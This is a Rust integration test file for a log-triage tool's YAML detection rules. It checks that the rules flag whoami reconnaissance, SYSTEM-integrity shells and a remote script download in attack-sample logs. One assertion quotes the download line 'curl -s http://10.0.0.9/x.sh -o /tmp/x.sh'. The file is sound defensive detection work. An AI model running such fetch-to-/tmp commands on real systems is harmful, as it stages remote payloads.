//! Integration tests for `--rules <DIR>` YAML rule loading and execution.

use std::collections::BTreeSet;
use std::fs;
use std::path::PathBuf;
use std::process::{Command, Output};

use serde_json::Value;

fn repo_path(rel: &str) -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR")).join(rel)
}

fn evtx_triage() -> Command {
    let mut cmd = Command::new(env!("CARGO_BIN_EXE_evtx-triage"));
    cmd.env_remove("NO_COLOR")
        .env_remove("CLICOLOR")
        .env_remove("CLICOLOR_FORCE")
        .env_remove("TERM");
    cmd
}

fn run_timeline(args: &[&str]) -> Output {
    evtx_triage()
        .arg("timeline")
        .args(args)
        .output()
        .expect("evtx-triage binary runs")
}

fn parse_jsonl(stdout: &[u8]) -> Vec<Value> {
    String::from_utf8(stdout.to_vec())
        .expect("stdout is UTF-8")
        .lines()
        .filter(|line| !line.is_empty())
        .map(|line| serde_json::from_str(line).expect("each line is a JSON object"))
        .collect()
}

fn file_name_only(path_str: &str) -> &str {
    path_str.rsplit(['/', '\\']).next().unwrap_or(path_str)
}

fn events_flagged_by<'a>(events: &'a [Value], rule_id: &str) -> Vec<(&'a Value, &'a Value)> {
    events
        .iter()
        .filter_map(|event| {
            let matching: Vec<&Value> = event["flags"]
                .as_array()?
                .iter()
                .filter(|flag| flag["rule"] == rule_id)
                .collect();
            assert!(
                matching.len() <= 1,
                "rule {rule_id} added more than one flag to event: {event}"
            );
            matching.into_iter().next().map(|flag| (event, flag))
        })
        .collect()
}

#[test]
fn example_rules_load_and_flag_expected_fixture_events() {
    let fixtures = repo_path("tests/fixtures");
    let rules_dir = repo_path("rules/examples");

    let output = run_timeline(&[
        fixtures.to_str().unwrap(),
        "--rules",
        rules_dir.to_str().unwrap(),
        "--format",
        "jsonl",
    ]);
    // `tests/fixtures` includes damaged format/linux fixtures alongside clean EVTX samples.
    assert_eq!(
        output.status.code(),
        Some(2),
        "stderr: {}",
        String::from_utf8_lossy(&output.stderr)
    );

    let events = parse_jsonl(&output.stdout);
    assert!(!events.is_empty());

    let stderr = String::from_utf8(output.stderr).expect("stderr is UTF-8");
    for rule_id in [
        "win_whoami_recon",
        "win_system_shell",
        "linux_remote_download",
    ] {
        assert!(
            stderr.contains(rule_id),
            "expected {rule_id} in summary on stderr:\n{stderr}"
        );
    }

    let whoami_hits = events_flagged_by(&events, "win_whoami_recon");
    assert_eq!(whoami_hits.len(), 2, "hits: {whoami_hits:?}");
    let whoami_records: BTreeSet<u64> = whoami_hits
        .iter()
        .map(|(ev, flag)| {
            assert_eq!(
                file_name_only(ev["file"].as_str().unwrap()),
                "babyshark_mimikatz_powershell.evtx"
            );
            assert_eq!(ev["kind"], "process_create");
            assert_eq!(flag["severity"], "low");
            assert_eq!(flag["attack"], serde_json::json!(["T1033"]));
            let reason = flag["reason"].as_str().unwrap();
            assert!(reason.contains("IEWIN7\\IEUser"), "reason: {reason}");
            assert!(reason.contains("whoami.exe"), "reason: {reason}");
            ev["record_id"].as_u64().unwrap()
        })
        .collect();
    assert_eq!(whoami_records, BTreeSet::from([14, 24]));

    let system_shell_hits = events_flagged_by(&events, "win_system_shell");
    assert_eq!(system_shell_hits.len(), 5, "hits: {system_shell_hits:?}");
    let system_shell_keys: BTreeSet<(&str, u64)> = system_shell_hits
        .iter()
        .map(|(ev, flag)| {
            assert_eq!(ev["kind"], "process_create");
            assert_eq!(ev["details"]["integrity_level"], "System");
            assert_eq!(flag["severity"], "medium");
            assert_eq!(
                flag["attack"],
                serde_json::json!(["T1059.001", "T1059.003"])
            );
            let reason = flag["reason"].as_str().unwrap();
            assert!(
                reason.starts_with("System-integrity shell "),
                "reason: {reason}"
            );
            (
                file_name_only(ev["file"].as_str().unwrap()),
                ev["record_id"].as_u64().unwrap(),
            )
        })
        .collect();
    assert_eq!(
        system_shell_keys,
        BTreeSet::from([
            ("LM_sysmon_psexec_smb_meterpreter.evtx", 9807),
            ("LM_sysmon_psexec_smb_meterpreter.evtx", 9808),
            ("LM_sysmon_psexec_smb_meterpreter.evtx", 9809),
            ("sysmon_20_21_1_CommandLineEventConsumer.evtx", 16116),
            ("privesc_roguepotato_sysmon_17_18.evtx", 141993),
        ])
    );

    let linux_hits = events_flagged_by(&events, "linux_remote_download");
    assert_eq!(linux_hits.len(), 1, "hits: {linux_hits:?}");
    let (linux_ev, linux_flag) = linux_hits[0];
    assert_eq!(
        file_name_only(linux_ev["file"].as_str().unwrap()),
        "audit.log"
    );
    assert_eq!(linux_ev["source"], "auditd");
    assert_eq!(linux_ev["kind"], "process_create");
    assert_eq!(linux_ev["record_id"], 462);
    assert_eq!(linux_ev["process"], "/usr/bin/curl");
    assert_eq!(linux_flag["severity"], "medium");
    assert_eq!(linux_flag["attack"], serde_json::json!(["T1105"]));
    assert!(
        linux_flag["reason"]
            .as_str()
            .unwrap()
            .contains("curl -s http://10.0.0.9/x.sh -o /tmp/x.sh")
    );

    // Built-in rules continue to run alongside YAML rules.
    assert!(!events_flagged_by(&events, "log_cleared").is_empty());
    assert!(!events_flagged_by(&events, "encoded_powershell").is_empty());
    assert!(!events_flagged_by(&events, "exec_from_tmp").is_empty());
}

#[test]
fn broken_rule_dir_exits_one_with_file_and_line_on_stderr_and_empty_stdout() {
    let sample = repo_path("tests/fixtures/format/Security_short_selected.evtx");
    let rules_dir = tempfile::tempdir().expect("tempdir");
    fs::write(
        rules_dir.path().join("broken.yml"),
        "id: broken_rule\ntitle: broken\nseverity: low\nall:\n  - field: command_line\n    containz: whoami\n",
    )
    .expect("write broken rule");

    let output = run_timeline(&[
        sample.to_str().unwrap(),
        "--rules",
        rules_dir.path().to_str().unwrap(),
        "--format",
        "jsonl",
    ]);
    assert_eq!(output.status.code(), Some(1), "{output:?}");
    assert!(
        output.stdout.is_empty(),
        "expected empty stdout, got: {}",
        String::from_utf8_lossy(&output.stdout)
    );
    let stderr = String::from_utf8(output.stderr).expect("stderr is UTF-8");
    assert!(stderr.starts_with("error:"), "stderr: {stderr}");
    assert!(stderr.contains("broken.yml:6:5:"), "stderr: {stderr}");
    assert!(
        stderr.contains("unknown operator \"containz\""),
        "stderr: {stderr}"
    );
}

#[test]
fn rule_id_equal_to_builtin_is_rejected() {
    let sample = repo_path("tests/fixtures/format/Security_short_selected.evtx");
    for builtin_id in ["encoded_powershell", "log_cleared"] {
        let rules_dir = tempfile::tempdir().expect("tempdir");
        fs::write(
            rules_dir.path().join("collision.yaml"),
            format!(
                "id: {builtin_id}\ntitle: duplicate id\nseverity: low\nall:\n  - field: host\n    equals: WS01\n"
            ),
        )
        .expect("write colliding rule");

        let output = run_timeline(&[
            sample.to_str().unwrap(),
            "--rules",
            rules_dir.path().to_str().unwrap(),
        ]);
        assert_eq!(output.status.code(), Some(1), "{output:?}");
        assert!(
            output.stdout.is_empty(),
            "expected empty stdout, got: {}",
            String::from_utf8_lossy(&output.stdout)
        );
        let stderr = String::from_utf8(output.stderr).expect("stderr is UTF-8");
        assert!(stderr.starts_with("error:"), "stderr: {stderr}");
        assert!(stderr.contains("collision.yaml:1:5:"), "stderr: {stderr}");
        assert!(stderr.contains(builtin_id), "stderr: {stderr}");
        assert!(
            stderr.contains("conflicts with a built-in rule"),
            "stderr: {stderr}"
        );
    }
}
